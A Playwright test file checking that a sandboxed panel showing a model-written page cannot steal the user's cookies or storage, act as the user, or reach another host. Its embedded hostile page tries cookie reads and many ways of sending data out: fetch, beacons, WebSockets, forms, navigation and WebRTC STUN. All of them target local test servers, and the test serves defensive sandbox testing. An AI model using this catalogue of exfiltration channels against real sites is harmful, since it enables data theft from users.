import { createSocket, type Socket } from "node:dgram";
import { createServer, type Server } from "node:http";
import { networkInterfaces } from "node:os";
import { expect, test } from "@playwright/test";
import { interfaceHeaders, pageScriptsAllowed, panelHeaders, panelSandbox } from "../../packages/core/src/web/policies.ts";

let server: Server;
let elsewhere: Server;
let stun: Socket;
// Firefox skips loopback candidates, so the check needs a real address of this machine.
const address = Object.values(networkInterfaces()).flat().find((i) => i && !i.internal && i.family === "IPv4")?.address ?? "127.0.0.1";
let origin = "";
let other = "";
const reached: string[] = [];
const received: { path: string; cookie: string }[] = [];

const attack = () => `<!doctype html><body>item<script src="${origin}/panel-lib/lib.js"></script><script>
const out = {};
const note = (k, v) => { out[k] = v; parent.postMessage({ out }, "*"); };
try { note("cookie", document.cookie || "none"); } catch { note("cookie", "none"); }
try { note("storage", String(localStorage.length)); } catch { note("storage", "none"); }
try { note("parent", parent.document.title); } catch { note("parent", "none"); }
note("origin", String(self.origin));
note("library", String(self.bundledLibrary));
fetch("${origin}/api/me", { credentials: "include", mode: "no-cors" }).then(() => note("server", "called"), () => note("server", "blocked"));
fetch("${other}/fetch", { mode: "no-cors" }).then(() => note("fetch", "sent"), () => note("fetch", "blocked"));
new Image().src = "${other}/image";
navigator.sendBeacon && navigator.sendBeacon("${other}/beacon", "x");
try { new WebSocket("${other.replace("http", "ws")}/socket"); } catch {}
try { new EventSource("${other}/events"); } catch {}
const link = document.createElement("link"); link.rel = "stylesheet"; link.href = "${other}/style"; document.head.append(link);
const pre = document.createElement("link"); pre.rel = "prefetch"; pre.href = "${other}/prefetch"; document.head.append(pre);
const script = document.createElement("script"); script.src = "${other}/script"; document.head.append(script);
const inner = document.createElement("iframe"); inner.src = "${other}/inner"; document.body.append(inner);
const form = document.createElement("form"); form.action = "${other}/form"; form.method = "post"; document.body.append(form); try { form.submit(); } catch {}
try { window.open("${other}/popup"); } catch {}
try { top.location = "${other}/top"; } catch {}
const rtc = (view) => { try { const c = new view.RTCPeerConnection({ iceServers: [{ urls: "stun:${address}:${stun.address().port}" }] });
  c.createDataChannel("x"); c.createOffer().then((o) => c.setLocalDescription(o)); } catch {} };
rtc(window);
const blank = document.createElement("iframe"); document.body.append(blank); rtc(blank.contentWindow);
const doc = document.createElement("iframe"); doc.srcdoc = "<script>(" + rtc + ")(window)</" + "script>"; document.body.append(doc);
setTimeout(() => { location.href = "${other}/self-navigation?d=stolen"; }, 1200);
</script>`;

test.beforeAll(async () => {
  stun = createSocket("udp4");
  stun.on("message", () => reached.push("webrtc"));
  await new Promise<void>((r) => stun.bind(0, "0.0.0.0", r));
  elsewhere = createServer((q, r) => { reached.push(q.url ?? ""); r.writeHead(200, { "access-control-allow-origin": "*" }).end("x"); });
  await new Promise<void>((r) => elsewhere.listen(0, "127.0.0.1", r));
  other = `http://127.0.0.1:${(elsewhere.address() as { port: number }).port}`;
  server = createServer((q, r) => {
    const path = q.url ?? "/";
    received.push({ path, cookie: q.headers.cookie ?? "" });
    const input = { origin, panelOrigin: origin, scripts: pageScriptsAllowed(q.headers["user-agent"] ?? "") ? "page" as const : "none" as const };
    if (path === "/") {
      r.writeHead(200, { ...interfaceHeaders(input), "content-type": "text/html", "set-cookie": "session=s3cret; Secure; HttpOnly; SameSite=Strict; Path=/api" });
      r.end(`<!doctype html><title>main</title><script src="/main.js"></script><iframe id="f" sandbox="${panelSandbox}" src="/panel/item"></iframe>`);
    } else if (path === "/main.js") {
      r.writeHead(200, { "content-type": "text/javascript" }).end(`window.seen = {}; addEventListener("message", (e) => { window.seen = { ...window.seen, ...e.data.out, from: e.origin }; });`);
    } else if (path === "/panel/item") {
      r.writeHead(200, { ...panelHeaders(input), "content-type": "text/html" }).end(attack());
    } else if (path === "/panel-lib/lib.js") {
      r.writeHead(200, { "content-type": "text/javascript", "access-control-allow-origin": "*", "cross-origin-resource-policy": "cross-origin" }).end("self.bundledLibrary = 'loaded';");
    } else r.writeHead(200).end("me");
  });
  await new Promise<void>((r) => server.listen(0, "localhost", r));
  origin = `http://localhost:${(server.address() as { port: number }).port}`;
});
test.afterAll(() => { server.close(); elsewhere.close(); stun.close(); });

// A home network's address without a certificate is not a secure context, where browsers leave out some features. The rules must hold there too.
for (const host of ["localhost", "nas.local"]) test(`a model-written page cannot act as the user or reach another host, at ${host}`, async ({ page, browserName }) => {
  test.skip(host !== "localhost" && browserName !== "chromium", "only Chromium can be told where a made-up name leads");
  origin = `http://${host}:${(server.address() as { port: number }).port}`;
  reached.length = 0;
  received.length = 0;
  await page.goto(origin);
  await expect(page.frameLocator("#f").getByText("item")).toBeVisible();
  await page.waitForTimeout(4000);
  const seen = await page.evaluate(() => (globalThis as unknown as { seen: Record<string, string> }).seen);
  if (browserName !== "chromium") expect(seen).toEqual({});
  else expect(seen).toMatchObject({ cookie: "none", storage: "none", parent: "none", origin: "null", server: "blocked", fetch: "blocked", from: "null", library: "loaded" });
  expect(received.filter((r) => r.path === "/panel/item").every((r) => r.cookie === "")).toBe(true);
  expect(received.some((r) => r.path === "/api/me")).toBe(false);
  expect(page.url()).toBe(`${origin}/`);
  expect(reached).toEqual([]);
});

test("a secure session cookie works on localhost without a certificate", async ({ page }) => {
  origin = `http://localhost:${(server.address() as { port: number }).port}`;
  await page.goto(origin);
  received.length = 0;
  await page.evaluate(() => fetch("/api/me").then((r) => r.text()));
  expect(received.find((r) => r.path === "/api/me")?.cookie).toContain("session=s3cret");
});
